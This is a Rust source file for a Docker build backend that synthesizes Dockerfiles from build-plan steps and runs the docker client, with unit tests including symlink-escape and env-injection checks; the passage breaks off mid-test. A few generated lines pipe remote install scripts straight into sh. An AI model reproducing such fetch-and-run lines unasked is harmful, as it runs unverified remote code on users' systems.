//! Docker build backend.
//!
//! Same synthesized-execution approach as Python: every plan step is
//! rendered into a single containerized Dockerfile (build stage on
//! debian:trixie-slim with mise, artifacts exported from a scratch
//! stage via `--output`), then the selected docker client (docker /
//! depot / podman via CLI arg) runs the build as a subprocess.

use std::path::{Path, PathBuf};

use anyhow::{bail, ensure, Context, Result};
use base64::Engine as _;
use indexmap::IndexMap;
use sha2::{Digest, Sha256};

use crate::operation::OperationContext;
use crate::plan::{DependencyBackend, Mount, Package, Step};

use crate::build::BuildBackend;

/// Keep the Docker reference independent of the project's display name.
/// The digest distinguishes names that normalize to the same ASCII slug.
pub(crate) fn internal_image_name(name: &str) -> String {
    let slug = name
        .chars()
        .map(|character| character.to_ascii_lowercase())
        .map(|character| {
            if character.is_ascii_alphanumeric() {
                character
            } else {
                '-'
            }
        })
        .collect::<String>();
    let slug = slug.trim_matches('-');
    let slug = if slug.is_empty() { "app" } else { slug };
    let slug = slug.chars().take(48).collect::<String>();
    let slug = slug.trim_end_matches('-');
    let digest = format!("{:x}", Sha256::digest(name.as_bytes()));
    format!("anybuild-{slug}-{}", &digest[..12])
}

/// Port of `DockerBuildBackend.mise_mapper`.
fn mise_source(dependency: &str) -> Option<&'static str> {
    Some(match dependency {
        "php" => "github:adwinying/php",
        "go-wasix" => "github:wasix-org/go[bin_path=bin]",
        "hugo" => "github:gohugoio/hugo[matching_regex=^hugo_extended_[0-9]]",
        _ => return None,
    })
}

pub(crate) fn dependency_install_contents(dependency: &Package) -> Result<String> {
    match dependency.backend {
        DependencyBackend::Default => {}
        DependencyBackend::Mise => {
            let spec = dependency.mise_tool_spec();
            let command = serde_json::to_string(&["mise", "use", "--global", "--", &spec])?;
            return Ok(format!(
                "RUN --mount=type=cache,target=/mise/cache,sharing=locked {command}\n"
            ));
        }
        DependencyBackend::Wasmer => {
            bail!("Dependency {dependency} requires the Wasmer runner")
        }
    }
    let mut contents = String::new();
    if dependency.name == "bash" {
        return Ok(contents);
    }
    if dependency.name == "sendmail" {
        contents.push_str(
            "RUN --mount=type=cache,target=/var/cache/apt,sharing=locked --mount=type=cache,target=/var/lib/apt/lists,sharing=locked if ! command -v sendmail >/dev/null 2>&1; then rm -f /etc/apt/apt.conf.d/docker-clean && apt-get update && DEBIAN_FRONTEND=noninteractive apt-get -y --no-install-recommends install sendmail-bin; fi\n",
        );
        return Ok(contents);
    }
    if dependency.name == "pie" {
        contents.push_str(
            "RUN --mount=type=cache,target=/var/cache/apt,sharing=locked --mount=type=cache,target=/var/lib/apt/lists,sharing=locked rm -f /etc/apt/apt.conf.d/docker-clean && apt-get update && apt-get -y --no-install-recommends install gcc make autoconf libtool bison re2c pkg-config libpq-dev\n",
        );
        contents.push_str(
            "RUN curl -L --output /usr/bin/pie https://github.com/php/pie/releases/download/1.2.0/pie.phar && chmod +x /usr/bin/pie\n",
        );
        return Ok(contents);
    }
    if dependency.name == "composer" {
        let version = dependency.version.as_deref().unwrap_or("2.9.2");
        contents.push_str(&format!(
            "RUN curl -L --output /usr/bin/composer https://github.com/composer/composer/releases/download/{version}/composer.phar && chmod +x /usr/bin/composer\n"
        ));
        return Ok(contents);
    }
    if dependency.name == "static-web-server" {
        if let Some(version) = dependency.version.as_deref() {
            contents.push_str(&format!("ENV SWS_INSTALL_VERSION={version}\n"));
        }
        contents.push_str(
            "RUN curl --proto '=https' --tlsv1.2 -sSfL https://get.static-web-server.net | sh\n",
        );
        return Ok(contents);
    }

    let package_name = mise_source(&dependency.name).unwrap_or(dependency.name.as_str());
    if let Some(version) = dependency.version.as_deref() {
        contents.push_str(&format!(
            "RUN --mount=type=cache,target=/mise/cache,sharing=locked mise use --global \"{package_name}@{version}\"\n"
        ));
    } else {
        contents.push_str(&format!(
            "RUN --mount=type=cache,target=/mise/cache,sharing=locked mise use --global \"{package_name}\"\n"
        ));
    }
    Ok(contents)
}

/// The build-stage preamble.
const DOCKERFILE_HEADER: &str = "\
# syntax=docker/dockerfile:1.7-labs
FROM debian:trixie-slim AS build

RUN --mount=type=cache,target=/var/cache/apt,sharing=locked \\
    --mount=type=cache,target=/var/lib/apt/lists,sharing=locked \\
    rm -f /etc/apt/apt.conf.d/docker-clean \\
    && apt-get update \\
    && apt-get -y --no-install-recommends install \\
        build-essential gcc make autoconf libtool bison \\
        dpkg-dev pkg-config re2c locate \\
        libmariadb-dev libmariadb-dev-compat libpq-dev libsqlite3-dev \\
        libvips-dev default-libmysqlclient-dev libmagickwand-dev \\
        libicu-dev libxml2-dev libxslt-dev libyaml-dev \\
        sudo curl ca-certificates unzip git

SHELL [\"/bin/bash\", \"-o\", \"pipefail\", \"-c\"]
";

pub(crate) const MISE_SETUP: &str = r#"ENV MISE_DATA_DIR="/mise"
ENV MISE_CONFIG_DIR="/mise"
ENV MISE_CACHE_DIR="/mise/cache"
ENV MISE_INSTALL_PATH="/usr/local/bin/mise"
ENV PATH="/mise/shims:$PATH"

RUN curl -fsSL https://mise.run | MISE_VERSION=v2026.12.15 sh
"#;

fn environment_contents(
    operation: &OperationContext,
    build_env: &IndexMap<String, String>,
) -> String {
    let mut contents = String::new();
    for (name, value) in build_env {
        if !crate::sdk::is_valid_env_name(name) {
            operation.emit(crate::event::Event::Diagnostic {
                level: crate::event::DiagnosticLevel::Warning,
                message: format!(
                    "Skipping environment variable {name:?}: a name must be letters, digits and underscores, and cannot start with a digit"
                ),
            });
            continue;
        }
        if name == "PATH" {
            operation.emit(crate::event::Event::Diagnostic {
                level: crate::event::DiagnosticLevel::Warning,
                message:
                    "Ignoring PATH: the build image sets its own; use a plan path step to extend it"
                        .to_owned(),
            });
            continue;
        }
        // A newline cannot be carried on a single ENV line.
        if value.contains('\n') || value.contains('\r') {
            operation.emit(crate::event::Event::Diagnostic {
                level: crate::event::DiagnosticLevel::Warning,
                message: format!(
                    "Skipping environment variable {name}: values containing line breaks cannot be passed to a Docker build"
                ),
            });
            continue;
        }
        contents.push_str(&format!(
            "ENV {name}=\"{}\"\n",
            escape_environment_value(value)
        ));
    }
    contents
}

/// Escape a value for a double-quoted Dockerfile `ENV` instruction.
///
/// An unescaped `"` would end the instruction early and let the rest inject
/// further directives; `$` is escaped so values are taken literally.
fn escape_environment_value(value: &str) -> String {
    let mut escaped = String::with_capacity(value.len());
    for character in value.chars() {
        if matches!(character, '\\' | '"' | '$') {
            escaped.push('\\');
        }
        escaped.push(character);
    }
    escaped
}

/// Python's `Path.absolute()`: prefix with the cwd, no normalization.
fn absolute_path(path: &Path) -> PathBuf {
    if path.is_absolute() {
        path.to_path_buf()
    } else {
        std::env::current_dir()
            .map(|cwd| cwd.join(path))
            .unwrap_or_else(|_| path.to_path_buf())
    }
}

fn path_str(path: &Path) -> String {
    path.to_string_lossy().into_owned()
}

fn b64(bytes: &[u8]) -> String {
    base64::engine::general_purpose::STANDARD.encode(bytes)
}

/// Port of `builders/docker.py::DockerBuildBackend`.
pub struct DockerBuildBackend {
    pub src_dir: PathBuf,
    pub assets_path: PathBuf,
    pub anybuild_dir: PathBuf,
    pub docker_path: PathBuf,
    pub docker_out_path: PathBuf,
    pub docker_file_path: PathBuf,
    pub docker_name_path: PathBuf,
    pub docker_ignore_path: PathBuf,
    pub docker_client: String,
    pub docker_opts: Option<String>,
    runtime_path: Option<String>,
    operation: OperationContext,
}

impl DockerBuildBackend {
    pub fn new(
        src_dir: PathBuf,
        assets_path: PathBuf,
        docker_client: Option<String>,
        docker_opts: Option<String>,
        anybuild_dir: Option<PathBuf>,
        operation: OperationContext,
    ) -> Result<Self> {
        let anybuild_dir = anybuild_dir.unwrap_or_else(|| src_dir.join(".anybuild"));
        let docker_path = anybuild_dir.join("docker");
        std::fs::create_dir_all(&docker_path)
            .with_context(|| format!("creating {}", docker_path.display()))?;
        Ok(Self {
            src_dir,
            assets_path,
            anybuild_dir,
            docker_out_path: docker_path.join("out"),
            docker_file_path: docker_path.join("Dockerfile"),
            docker_name_path: docker_path.join("name"),
            docker_ignore_path: docker_path.join("Dockerfile.dockerignore"),
            docker_path,
            docker_client: docker_client.unwrap_or_else(|| "docker".to_owned()),
            docker_opts,
            runtime_path: None,
            operation,
        })
    }

    /// Port of `get_mount_path` (relative form).
    fn get_mount_path(&self, name: &str) -> PathBuf {
        if name == "app" {
            PathBuf::from("app")
        } else {
            PathBuf::from("opt").join(name)
        }
    }

    /// Port of `print_dockerfile` (rich Panel(Syntax(..., "dockerfile"))).
    fn print_dockerfile(&self, contents: &str) {
        crate::build::report::print_syntax_panel(&self.operation, contents, "dockerfile");
    }

    /// Port of `build_dockerfile`: write the Dockerfile and run the
    /// selected docker client.
    fn build_dockerfile(
        &self,
        image_name: &str,
        contents: &str,
        contexts: &[(String, PathBuf)],
    ) -> Result<()> {
        std::fs::write(&self.docker_file_path, contents)?;
        std::fs::write(&self.docker_name_path, image_name)?;
        self.print_dockerfile(contents);
        let mut extra_args: Vec<String> = Vec::new();
        if let Some(docker_opts) = &self.docker_opts {
            // Python appends the raw opts string as a single argument.
            extra_args.push(docker_opts.clone());
        }
        let mut cmd = std::process::Command::new(&self.docker_client);
        self.operation.prepare_command(&mut cmd);
        cmd.arg("build")
            .arg("-f")
            .arg(absolute_path(&self.docker_file_path))
            .arg("-t")
            .arg(image_name)
            .arg("--platform")
            .arg("linux/amd64")
            .arg("--output")
            .arg(absolute_path(&self.docker_out_path))
            .arg(".")
            .args(&extra_args)
            .current_dir(absolute_path(&self.src_dir));
        for (name, path) in contexts {
            cmd.arg("--build-context")
                .arg(format!("{name}={}", absolute_path(path).display()));
        }
        let status = self
            .operation
            .command_status(&mut cmd)
            .with_context(|| format!("failed to run {}", self.docker_client))?;
        ensure!(
            status.success(),
            "Command {} build failed with exit code {:?}",
            self.docker_client,
            status.code()
        );
        Ok(())
    }

    fn filtered_copy_contexts(&self, steps: &[Step]) -> Result<Vec<(String, PathBuf)>> {
        let mut contexts = Vec::new();
        for (index, step) in steps.iter().enumerate() {
            let Step::Copy(step) = step else {
                continue;
            };
            if !step.gitignore || step.base != "source" || step.is_download() {
                continue;
            }
            let source = crate::build::local::resolve_in_root(
                &self.src_dir.canonicalize()?,
                &self.src_dir.join(&step.source),
            )?;
            if !source.is_dir() {
                continue;
            }
            let name = format!("anybuild_copy_{index}");
            let target = self.docker_path.join("contexts").join(&name);
            let mut patterns = step.ignore.clone().unwrap_or_default();
            patterns.extend([".anybuild".to_owned(), "Anybuild".to_owned()]);
            crate::build::local::copy_tree_with_gitignore(&source, &target, &patterns)?;
            contexts.push((name, target));
        }
        Ok(contexts)
    }

    /// The Dockerfile synthesis from `build` (factored out so it is unit
    /// testable without a docker client). Mutates `env` exactly as the
    /// Python step loop does; the final PATH becomes the runtime path.
    fn dockerfile_contents(
        &self,
        env: &mut IndexMap<String, String>,
        build_env: &IndexMap<String, String>,
        mounts: &[Mount],
        steps: &[Step],
    ) -> Result<String> {
        let mut docker_file_contents = String::from(DOCKERFILE_HEADER);
        docker_file_contents.push_str(MISE_SETUP);
        docker_file_contents.push_str(&environment_contents(&self.operation, build_env));

        for mount in mounts {
            docker_file_contents.push_str(&format!(
                "RUN mkdir -p {}\n",
                path_str(&absolute_path(&mount.build_path))
            ));
        }

        for (index, step) in steps.iter().enumerate() {
            match step {
                Step::Workdir(step) => {
                    docker_file_contents.push_str(&format!(
                        "WORKDIR {}\n",
                        path_str(&absolute_path(&step.path))
                    ));
                }
                Step::Run(step) => {
                    let inputs = step.inputs.as_deref().unwrap_or(&[]);
                    let pre = if !inputs.is_empty() {
                        let mut parents: Vec<String> = inputs
                            .iter()
                            .filter_map(|input| {
                                let parent = Path::new(input).parent()?;
                                let parent = path_str(parent);
                                (!parent.is_empty() && parent != ".").then_some(parent)
                            })
                            .collect();
                        parents.sort();
                        parents.dedup();
                        for parent in &parents {
                            docker_file_contents.push_str(&format!("RUN mkdir -p {parent}\n"));
                        }
                        let mut pre = String::from("\\\n  ");
                        for input in inputs {
                            pre.push_str(&format!(
                                "--mount=type=bind,source={input},target={input} \\\n  "
                            ));
                        }
                        pre
                    } else {
                        String::new()
                    };
                    docker_file_contents.push_str(&format!("RUN {pre}{}\n", step.command));
                }
                Step::Copy(step) => {
                    if step.is_download() {
                        docker_file_contents
                            .push_str(&format!("ADD {} {}\n", step.source, step.target));
                    } else if step.base == "assets" {
                        let asset_path = self.assets_path.join(&step.source);
                        if asset_path.is_file() {
                            let content_base64 = b64(&std::fs::read(&asset_path)?);
                            docker_file_contents.push_str(&format!(
                                "RUN echo '{content_base64}' | base64 -d > {}\n",
                                step.target
                            ));
                        } else if asset_path.is_dir() {
                            bail!(
                                "Asset {} is a directory, anybuild doesn't currently support coppying assets directories inside Docker",
                                step.source
                            );
                        } else {
                            bail!("Asset {} does not exist", step.source);
                        }
                    } else if step.gitignore && self.src_dir.join(&step.source).is_dir() {
                        // Named contexts keep Git's nested/negated rules intact.
                        let target = serde_json::to_string(&step.target)?;
                        docker_file_contents.push_str(&format!(
                            "COPY --from=anybuild_copy_{index} [\".\", {target}]\n"
                        ));
                    } else {
                        let exclude = match step.ignore.as_deref() {
                            Some(ignore) if !ignore.is_empty() => {
                                let items: Vec<String> = ignore
                                    .iter()
                                    .map(|ignore| format!("  --exclude={ignore}"))
                                    .collect();
                                format!(" \\\n{} \\\n ", items.join(" \\\n"))
                            }
                            _ => String::new(),
                        };
                        docker_file_contents
                            .push_str(&format!("COPY{exclude} {} {}\n", step.source, step.target));
                    }
                }
                Step::Env(step) => {
                    let env_vars: Vec<String> = step
                        .variables
                        .iter()
                        .map(|(key, value)| format!("{key}={value}"))
                        .collect();
                    docker_file_contents.push_str(&format!("ENV {}\n", env_vars.join(" ")));
                    for (key, value) in &step.variables {
                        env.insert(key.clone(), value.clone());
                    }
                }
                Step::Path(step) => {
                    docker_file_contents.push_str(&format!("ENV PATH={}:$PATH\n", step.path));
                    let pathsep = if cfg!(windows) { ';' } else { ':' };
                    let current = env.get("PATH").cloned().unwrap_or_default();
                    env.insert(
                        "PATH".to_owned(),
                        format!("{}{pathsep}{current}", step.path),
                    );
                }
                Step::WriteFile(step) => {
                    let content_base64 = b64(step.content.as_bytes());
                    let target_path = Path::new(&step.path);
                    // Python's Path("x").parent is "." (not "").
                    let parent = match target_path.parent().map(path_str) {
                        Some(parent) if !parent.is_empty() => parent,
                        _ => ".".to_owned(),
                    };
                    docker_file_contents.push_str(&format!(
                        "RUN mkdir -p {parent} && echo '{content_base64}' | base64 -d > {}\n",
                        step.path
                    ));
                }
                Step::Use(step) => {
                    for dependency in &step.dependencies {
                        docker_file_contents.push_str(&dependency_install_contents(dependency)?);
                    }
                }
            }
        }

        docker_file_contents.push_str("\nFROM scratch\n");
        for mount in mounts {
            docker_file_contents.push_str(&format!(
                "COPY --from=build {} {}\n",
                mount.build_path.display(),
                mount.build_path.display()
            ));
        }

        Ok(docker_file_contents)
    }
}

impl BuildBackend for DockerBuildBackend {
    /// Port of `build`: synthesize the Dockerfile from the plan steps and
    /// run the docker client build.
    fn build(
        &mut self,
        name: &str,
        env: &IndexMap<String, String>,
        build_env: &IndexMap<String, String>,
        mounts: &[Mount],
        steps: &[Step],
    ) -> Result<()> {
        let base_path = self.docker_path.clone();
        let _ = std::fs::remove_dir_all(&base_path);
        std::fs::create_dir_all(&base_path)?;

        // The trait passes env immutably; Python mutates the caller's
        // dict. The only observable side channel is the runtime PATH,
        // surfaced through `get_runtime_path`.
        let mut env = env.clone();
        let contexts = self.filtered_copy_contexts(steps)?;
        let docker_file_contents = self.dockerfile_contents(&mut env, build_env, mounts, steps)?;

        self.runtime_path = env.get("PATH").cloned();

        std::fs::write(
            &self.docker_ignore_path,
            "\n.anybuild\nAnybuild\n.shipit\nShipit\n",
        )?;
        crate::build::report::build_started(&self.operation);
        let started_at = std::time::Instant::now();
        self.build_dockerfile(&internal_image_name(name), &docker_file_contents, &contexts)?;
        crate::build::report::success(
            &self.operation,
            format!(
                "Build complete in {:.2}s",
                started_at.elapsed().as_secs_f64()
            ),
        );
        Ok(())
    }

    fn get_build_mount_path(&self, name: &str) -> PathBuf {
        PathBuf::from("/").join(self.get_mount_path(name))
    }

    fn get_artifact_mount_path(&self, name: &str) -> PathBuf {
        self.docker_out_path.join(self.get_mount_path(name))
    }

    fn get_volume_path(&self, name: &str) -> PathBuf {
        self.anybuild_dir.join("volumes").join(name)
    }

    fn get_runtime_path(&self) -> Option<String> {
        self.runtime_path.clone()
    }

    fn artifact_platform(&self) -> Option<&str> {
        Some("linux/amd64")
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::plan::{
        CopyStep, EnvStep, Package, PathStep, RunStep, UseStep, WorkdirStep, WriteFileStep,
    };

    fn backend(root: &Path) -> DockerBuildBackend {
        DockerBuildBackend::new(
            root.join("src"),
            root.join("assets"),
            None,
            None,
            None,
            OperationContext::for_test(),
        )
        .unwrap()
    }

    fn gitignored_copy(source: &str) -> Step {
        Step::Copy(CopyStep {
            source: source.into(),
            target: "/app".into(),
            base: "source".into(),
            ignore: None,
            gitignore: true,
        })
    }

    #[test]
    fn test_mount_paths() {
        let tmp = tempfile::tempdir().unwrap();
        let backend = backend(tmp.path());
        assert_eq!(backend.get_build_mount_path("app"), PathBuf::from("/app"));
        assert_eq!(
            backend.get_build_mount_path("data"),
            PathBuf::from("/opt/data")
        );
        assert_eq!(
            backend.get_artifact_mount_path("app"),
            backend.docker_out_path.join("app")
        );
        assert_eq!(
            backend.get_artifact_mount_path("data"),
            backend.docker_out_path.join("opt").join("data")
        );
        assert_eq!(
            backend.get_volume_path("db"),
            backend.anybuild_dir.join("volumes").join("db")
        );
    }

    #[test]
    fn image_names_are_valid_bounded_and_distinct_from_display_names() {
        let names = [
            "My Project",
            "Chat",
            "p2cj1 (1)",
            "៥០០០-years",
            &"Long Project Name ".repeat(30),
            "!!!",
        ];
        for name in names {
            let image = internal_image_name(name);
            assert!(image.len() <= 128, "{image}");
            assert!(image.starts_with("anybuild-"), "{image}");
            assert!(
                image
                    .chars()
                    .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-'),
                "{image}"
            );
        }
        assert_ne!(internal_image_name("Chat"), internal_image_name("chat"));
        assert_ne!(internal_image_name("a b"), internal_image_name("a-b"));
    }

    #[test]
    #[cfg(unix)]
    fn docker_build_uses_internal_tag() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let mut backend = backend(tmp.path());
        std::fs::create_dir_all(&backend.src_dir).unwrap();
        let client = tmp.path().join("docker");
        let log = tmp.path().join("args");
        std::fs::write(
            &client,
            format!("#!/bin/sh\nprintf '%s\\n' \"$@\" > '{}'\n", log.display()),
        )
        .unwrap();
        std::fs::set_permissions(&client, std::fs::Permissions::from_mode(0o755)).unwrap();
        backend.docker_client = client.display().to_string();

        let project_name = "My Project (1)";
        backend
            .build(project_name, &IndexMap::new(), &IndexMap::new(), &[], &[])
            .unwrap();
        let args = std::fs::read_to_string(&log).unwrap();
        let words = args.lines().collect::<Vec<_>>();
        let tag = words.windows(2).find(|w| w[0] == "-t").unwrap()[1];
        assert_eq!(tag, internal_image_name(project_name));
        assert_eq!(
            std::fs::read_to_string(&backend.docker_name_path).unwrap(),
            tag
        );
    }

    #[test]
    #[cfg(unix)]
    fn gitignored_node_context_rejects_outside_canary_before_docker_runs() {
        use std::os::unix::fs::symlink;

        let tmp = tempfile::tempdir().unwrap();
        let mut backend = backend(tmp.path());
        backend.docker_client = tmp.path().join("unused-docker").display().to_string();
        let web = backend.src_dir.join("web");
        std::fs::create_dir(&web).unwrap();
        std::fs::write(
            web.join("package.json"),
            r#"{"scripts":{"build":"vite build"},"devDependencies":{"vite":"8.2.0"}}"#,
        )
        .unwrap();
        std::fs::write(tmp.path().join("canary"), "outside the project").unwrap();
        symlink("../../canary", web.join("leak")).unwrap();

        let plan = crate::Anybuild::new(&backend.src_dir)
            .with_subdir("web")
            .plan(crate::PlanOptions {
                build_environment: crate::BuildEnvironment::Docker(Default::default()),
                ..Default::default()
            })
            .unwrap();
        let steps = &plan.serve.build;
        let index = steps
            .iter()
            .position(|step| matches!(step, Step::Copy(copy) if copy.gitignore))
            .expect("Node source copy");
        let error = backend
            .build("app", &IndexMap::new(), &IndexMap::new(), &[], steps)
            .unwrap_err();
        let staged = backend
            .docker_path
            .join(format!("contexts/anybuild_copy_{index}/web/leak"));
        assert!(staged.symlink_metadata().is_err(), "staged the canary");
        assert!(error.to_string().contains("outside"), "{error:#}");
        assert!(!backend.docker_file_path.exists());
    }

    #[test]
    #[cfg(unix)]
    fn gitignored_context_rejects_link_chains_and_symlinked_copy_roots() {
        use std::os::unix::fs::symlink;

        let tmp = tempfile::tempdir().unwrap();
        let backend = backend(tmp.path());
        let outside = tmp.path().join("src-other");
        std::fs::create_dir_all(outside.join("nested")).unwrap();
        std::fs::write(outside.join("nested/canary"), "outside").unwrap();
        std::fs::write(backend.src_dir.join(".gitignore"), "ignored\n").unwrap();
        symlink(&outside, backend.src_dir.join("ignored")).unwrap();
        symlink("ignored/nested", backend.src_dir.join("alias")).unwrap();

        // The intermediate link is excluded, so the walk must catch the
        // escape through alias itself, regardless of directory order.
        for source in [".", "alias", "ignored/nested"] {
            let steps = [gitignored_copy(source)];
            let error = backend.filtered_copy_contexts(&steps).unwrap_err();
            assert!(error.to_string().contains("outside"), "{source}: {error:#}");
            let context = backend.docker_path.join("contexts/anybuild_copy_0");
            assert!(!context.join("alias").is_symlink());
            assert!(!context.join("alias/canary").exists());
            assert!(!context.join("canary").exists());
        }
    }

    #[test]
    #[cfg(unix)]
    fn gitignored_context_preserves_links_inside_the_staged_tree() {
        use std::os::unix::fs::symlink;

        let tmp = tempfile::tempdir().unwrap();
        let backend = backend(tmp.path());
        let source = &backend.src_dir;
        std::fs::create_dir(source.join("web")).unwrap();
        std::fs::write(source.join("web/main.js"), "hello").unwrap();
        std::fs::write(source.join(".gitignore"), "ignored\n").unwrap();
        symlink(tmp.path(), source.join("ignored")).unwrap();
        symlink("main.js", source.join("web/entry.js")).unwrap();
        symlink(source.join("web"), source.join("public")).unwrap();

        let contexts = backend
            .filtered_copy_contexts(&[gitignored_copy(".")])
            .unwrap();
        let context = &contexts[0].1;
        assert!(context.join("ignored").symlink_metadata().is_err());
        assert!(context.join("public").is_symlink());
        assert_eq!(
            std::fs::read_link(context.join("web/entry.js")).unwrap(),
            Path::new("main.js")
        );
        assert_eq!(
            context.join("public/entry.js").canonicalize().unwrap(),
            context.join("web/main.js").canonicalize().unwrap()
        );
    }

    #[test]
    #[cfg(unix)]
    fn gitignored_copies_use_filtered_named_contexts_and_rebuild_cleanly() {
        use std::os::unix::fs::PermissionsExt;
        let tmp = tempfile::tempdir().unwrap();
        let mut backend = backend(tmp.path());
        let source = &backend.src_dir;
        std::fs::create_dir_all(source.join("nested")).unwrap();
        std::fs::write(source.join(".gitignore"), ".env\n*.log\n!keep.log\n").unwrap();
        std::fs::write(source.join(".env"), "DUMMY=not-a-secret").unwrap();
        std::fs::write(source.join("main.py"), "print('hello')").unwrap();
        std::fs::write(source.join("keep.log"), "keep").unwrap();
        std::fs::write(source.join("nested/drop.log"), "drop").unwrap();
        std::fs::write(source.join("nested/.gitignore"), "cache\n").unwrap();
        std::fs::write(source.join("nested/cache"), "drop").unwrap();
        let client = tmp.path().join("docker");
        let log = tmp.path().join("args");
        std::fs::write(
            &client,
            format!("#!/bin/sh\nprintf '%s\\n' \"$@\" > '{}'\n", log.display()),
        )
        .unwrap();
        std::fs::set_permissions(&client, std::fs::Permissions::from_mode(0o755)).unwrap();
        backend.docker_client = client.display().to_string();
        let steps = vec![
            gitignored_copy("."),
            Step::Copy(CopyStep {
                source: ".".into(),
                target: "/raw".into(),
                base: "source".into(),
                ignore: None,
                gitignore: false,
            }),
        ];
        backend
            .build("app", &IndexMap::new(), &IndexMap::new(), &[], &steps)
            .unwrap();
        let context = backend.docker_path.join("contexts/anybuild_copy_0");
        assert!(context.join("main.py").is_file());
        assert!(context.join("keep.log").is_file());
        for excluded in [".env", "nested/drop.log", "nested/cache", ".anybuild"] {
            assert!(!context.join(excluded).exists(), "{excluded}");
        }
        let args = std::fs::read_to_string(&log).unwrap();
        assert!(args.contains("--build-context\nanybuild_copy_0="));
        let dockerfile = std::fs::read_to_string(&backend.docker_file_path).unwrap();
        assert!(dockerfile.contains("COPY --from=anybuild_copy_0 [\".\", \"/app\"]"));
        assert!(dockerfile.contains("COPY . /raw"));
        std::fs::write(backend.src_dir.join(".gitignore"), "main.py\n").unwrap();
        backend
            .build("app", &IndexMap::new(), &IndexMap::new(), &[], &steps)
            .unwrap();
        assert!(!context.join("main.py").exists());
    }

    #[test]
    #[ignore = "requires a Docker engine"]
    fn gitignored_named_context_builds_with_docker() {
        let tmp = tempfile::tempdir().unwrap();
        let backend = backend(tmp.path());
        std::fs::write(backend.src_dir.join(".gitignore"), ".env\n").unwrap();
        std::fs::write(backend.src_dir.join(".env"), "DUMMY=not-a-secret").unwrap();
        std::fs::write(backend.src_dir.join("main.py"), "print('hello')").unwrap();
        let steps = [gitignored_copy(".")];
        let contexts = backend.filtered_copy_contexts(&steps).unwrap();
        let generated = backend
            .dockerfile_contents(&mut IndexMap::new(), &IndexMap::new(), &[], &steps)
            .unwrap();
        // Exercise the generated COPY with Docker without downloading a toolchain.
        let copies = generated
            .lines()
            .filter(|line| line.starts_with("COPY --from=anybuild_copy_"))
            .collect::<Vec<_>>()
            .join("\n");
        backend
            .build_dockerfile(
                "anybuild-gitignore-test",
                &format!("FROM scratch\n{copies}\n"),
                &contexts,
            )
            .unwrap();
        assert!(backend.docker_out_path.join("app/main.py").is_file());
        assert!(!backend.docker_out_path.join("app/.env").exists());
    }

    #[test]
    fn hugo_install_uses_versioned_extended_release() {
        let dependency = Package {
            name: "hugo".into(),
            backend: DependencyBackend::Default,
            version: Some("0.139.0".into()),
            architecture: None,
        };
        let contents = dependency_install_contents(&dependency).unwrap();
        assert!(contents.ends_with(
            "mise use --global \
             \"github:gohugoio/hugo[matching_regex=^hugo_extended_[0-9]]@0.139.0\"\n"
        ));
    }

    #[test]
    fn go_wasix_install_uses_github_backend() {
        let dependency = Package {
            name: "go-wasix".into(),
            backend: DependencyBackend::Default,
            version: None,
            architecture: None,
        };
        let contents = dependency_install_contents(&dependency).unwrap();
        assert!(contents.ends_with("mise use --global \"github:wasix-org/go[bin_path=bin]\"\n"));
    }

    #[test]
    #[cfg(unix)]
    fn sendmail_install_skips_existing_binary_and_installs_when_missing() {
        use std::os::unix::fs::PermissionsExt;

        let dependency = Package {
            name: "sendmail".to_owned(),
            backend: DependencyBackend::Default,
            version: None,
            architecture: None,
        };
        let contents = dependency_install_contents(&dependency).unwrap();
        let script = &contents[contents.find("if ! command").unwrap()..];
        for installed in [false, true] {
            let temporary = tempfile::tempdir().unwrap();
            let bin = temporary.path().join("bin");
            std::fs::create_dir(&bin).unwrap();
            let calls = temporary.path().join("apt-calls");
            let mut commands = vec![
                ("rm", "#!/bin/sh\nexit 0\n"),
                (
                    "apt-get",
                    "#!/bin/sh\nprintf '%s\\n' \"$*\" >> \"$INSTALL_LOG\"\n",
                ),
            ];
            if installed {
                commands.push(("sendmail", "#!/bin/sh\nexit 0\n"));
            }
            for (name, source) in commands {
                let path = bin.join(name);
                std::fs::write(&path, source).unwrap();
                std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
            }
            let output = std::process::Command::new("/bin/sh")
                .args(["-c", script])
                .env("PATH", &bin)
                .env("INSTALL_LOG", &calls)
                .output()
                .unwrap();
            assert!(output.status.success(), "{output:?}");
            let calls = std::fs::read_to_string(calls).unwrap_or_default();
            let expected = if installed {
                ""
            } else {
                "update\n-y --no-install-recommends install sendmail-bin\n"
            };
            assert_eq!(calls, expected);
        }
    }

    #[test]
    fn test_dockerfile_contents_renders_steps_like_python() {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(tmp.path().join("assets")).unwrap();
        std::fs::write(tmp.path().join("assets").join("cfg.ini"), "hi").unwrap();
        let backend = backend(tmp.path());

        let mounts = vec![Mount {
            name: "app".to_owned(),
            build_path: PathBuf::from("/app"),
            serve_path: PathBuf::from("/app"),
        }];
        let steps = vec![
            Step::Workdir(WorkdirStep {
                path: PathBuf::from("/app"),
            }),
            Step::Use(UseStep {
                dependencies: vec![
                    Package {
                        name: "php".to_owned(),
                        backend: DependencyBackend::Default,
                        version: Some("8.3.29".to_owned()),
                        architecture: None,
                    },
                    Package {
                        name: "composer".to_owned(),
                        backend: DependencyBackend::Default,
                        version: None,
                        architecture: None,
                    },
                    Package {
                        name: "node".to_owned(),
                        backend: DependencyBackend::Default,
                        version: None,
                        architecture: None,
                    },
                    Package {
                        name: "bash".to_owned(),
                        backend: DependencyBackend::Default,
                        version: None,
                        architecture: None,
                    },
                    Package {
                        name: "jq".to_owned(),
                        backend: DependencyBackend::Mise,
                        version: None,
                        architecture: None,
                    },
                ],
            }),
            Step::Env(EnvStep {
                variables: [("FOO".to_owned(), "bar".to_owned())].into_iter().collect(),
            }),
            Step::Path(PathStep {
                path: "/custom/bin".to_owned(),
            }),
            Step::Run(RunStep {
                command: "npm install".to_owned(),
                inputs: Some(vec!["package.json".to_owned(), "web/app.json".to_owned()]),
                outputs: None,
                group: None,
            }),
            Step::Copy(CopyStep {
                source: ".".to_owned(),
                target: "/app".to_owned(),
                ignore: Some(vec!["node_modules".to_owned()]),
                gitignore: false,
                base: "source".to_owned(),
            }),
            Step::Copy(CopyStep {
                source: "cfg.ini".to_owned(),
                target: "/app/cfg.ini".to_owned(),
                ignore: None,
                gitignore: false,
                base: "assets".to_owned(),
            }),
            Step::WriteFile(WriteFileStep {
                path: "/etc/motd".to_owned(),
